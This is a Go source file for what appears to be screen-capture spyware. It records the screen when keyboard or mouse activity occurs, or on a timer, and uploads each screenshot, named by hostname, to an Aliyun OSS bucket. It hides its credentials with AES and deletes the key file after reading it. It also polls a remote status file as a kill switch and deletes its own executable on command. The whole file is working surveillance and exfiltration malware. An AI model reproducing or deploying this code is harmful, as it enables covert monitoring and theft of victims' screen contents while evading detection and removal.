package main

import (
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"flag"
	gowinkey "govnc/gowinkey"
	"image/png"
	"io"
	"os"
	"strconv"
	"strings"
	"time"

	"github.com/aliyun/aliyun-oss-go-sdk/oss"
	"github.com/vova616/screenshot"
)

var temp int64 = 0

func screen() {
	img, err := screenshot.CaptureScreen()
	if err != nil {
		return
	}
	f, err := os.Create("./ss.png")
	if err != nil {
		return
	}
	err = png.Encode(f, img)
	if err != nil {
		return
	}
	f.Close()
}

func getdir() string {
	directory := "./ss.png"
	dir := strings.Replace(directory, "\\", "/", -1)
	return dir
}

func uploadingfile(str1 []string, Seconds int) {
	client, err := oss.New(str1[3], str1[1], str1[2])
	if err != nil {
		return
	}

	statusTicker := time.NewTicker(30 * time.Minute)
	screenshotTicker := time.NewTicker(time.Duration(Seconds) * time.Second)
	defer statusTicker.Stop()
	defer screenshotTicker.Stop()

	for {
		select {
		case <-statusTicker.C:
			if !checkBucketWithRetry(client, str1[0]) {
				selfDestruct()
			}
		case <-screenshotTicker.C:
			if getsize() {
				screen()
				uploadToOSS(str1[3], str1[1], str1[2], str1[0], getdir())
			}
		}
	}
}

func aotu(str1 []string, Seconds int) {
	client, err := oss.New(str1[3], str1[1], str1[2])
	if err != nil {
		return
	}

	statusTicker := time.NewTicker(30 * time.Minute)
	defer statusTicker.Stop()

	events := gowinkey.Listen()
	for {
		select {
		case <-statusTicker.C:
			if !checkBucketWithRetry(client, str1[0]) {
				selfDestruct()
			}
		case e := <-events:
			if e.State != 0 {
				screen()
				time.Sleep(1 * time.Second)
				if getsize() {
					uploadToOSS(str1[3], str1[1], str1[2], str1[0], getdir())
					time.Sleep(time.Duration(Seconds) * time.Second)
				}
			} else if getsize() {
				screen()
				time.Sleep(1 * time.Second)
				uploadToOSS(str1[3], str1[1], str1[2], str1[0], getdir())
				time.Sleep(time.Duration(Seconds) * time.Second)
			}
		}
	}
}

func uploadToOSS(endpoint, accessKeyID, accessKeySecret, bucketName, localFile string) error {
	client, err := oss.New(endpoint, accessKeyID, accessKeySecret)
	if err != nil {
		return err
	}

	bucket, err := client.Bucket(bucketName)
	if err != nil {
		return err
	}

	hostname, _ := os.Hostname()
	now := strconv.FormatInt(time.Now().Unix(), 10)
	objectKey := hostname + "/" + hostname + "_" + now + ".jpg"

	err = bucket.PutObjectFromFile(objectKey, localFile)
	if err != nil {
		return err
	}
	return nil
}

func getsize() bool {
	fileInfo, err := os.Stat(getdir())
	if err != nil {
		return false
	}
	temp2 := fileInfo.Size()
	if temp == temp2 {
		return false
	} else {
		temp = temp2
		return true
	}
}

func readAndDeleteKey() ([]byte, error) {
	key, err := os.ReadFile("1.txt")
	if err != nil {
		return nil, err
	}
	
	err = os.Remove("1.txt")
	if err != nil {
		return nil, err
	}
	
	keyLen := len(key)
	if keyLen != 16 && keyLen != 24 && keyLen != 32 {
		return nil, err
	}
	
	return key, nil
}

func decrypt(key []byte, cryptoText string) (string, error) {
	ciphertext, err := base64.StdEncoding.DecodeString(cryptoText)
	if err != nil {
		return "", err
	}
	
	block, err := aes.NewCipher(key)
	if err != nil {
		return "", err
	}
	
	if len(ciphertext) < aes.BlockSize {
		return "", err
	}
	
	iv := ciphertext[:aes.BlockSize]
	ciphertext = ciphertext[aes.BlockSize:]
	
	stream := cipher.NewCFBDecrypter(block, iv)
	stream.XORKeyStream(ciphertext, ciphertext)
	
	return string(ciphertext), nil
}

func checkBucketStatus(client *oss.Client, bucketName string) (bool, error) {
	bucket, err := client.Bucket(bucketName)
	if err != nil {
		return false, err
	}

	// 下载状态文件
	body, err := bucket.GetObject("wxapistatus.txt")
	if err != nil {
		return false, err
	}
	defer body.Close()

	// 读取内容
	content, err := io.ReadAll(body)
	if err != nil {
		return false, err
	}

	return !strings.EqualFold(string(content), "false"), nil
}

func checkBucketWithRetry(client *oss.Client, bucketName string) bool {
	// 第一次检查
	status, err := checkBucketStatus(client, bucketName)
	if err == nil {
		return status
	}

	// 如果失败，等待1分钟后重试
	time.Sleep(1 * time.Minute)
	
	// 第二次检查
	status, err = checkBucketStatus(client, bucketName)
	if err != nil {
		return false
	}
	return status
}

func selfDestruct() {
	executable, err := os.Executable()
	if err != nil {
		return
	}
	os.Remove(executable)
	os.Exit(0)
}

func main() {
	var osskey string
	var Seconds int
	var auto bool
	
	flag.StringVar(&osskey, "o", "", "format: encrypted(bucketName:accessKeyId:accessKeySecret:endpoint)")
	flag.IntVar(&Seconds, "s", 10, "Interval time second")
	flag.BoolVar(&auto, "auto", true, "Screenshot according to the operation of mouse and keyboard")
	flag.Parse()
	
	if osskey != "" {
		key, err := readAndDeleteKey()
		if err != nil {
			return
		}
		
		decrypted, err := decrypt(key, osskey)
		if err != nil {
			return
		}
		
		str1 := strings.Split(decrypted, ":")
		if len(str1) != 4 {
			return
		}
		
		if auto {
			aotu(str1, Seconds)
		} else {
			uploadingfile(str1, Seconds)
		}
	}
}
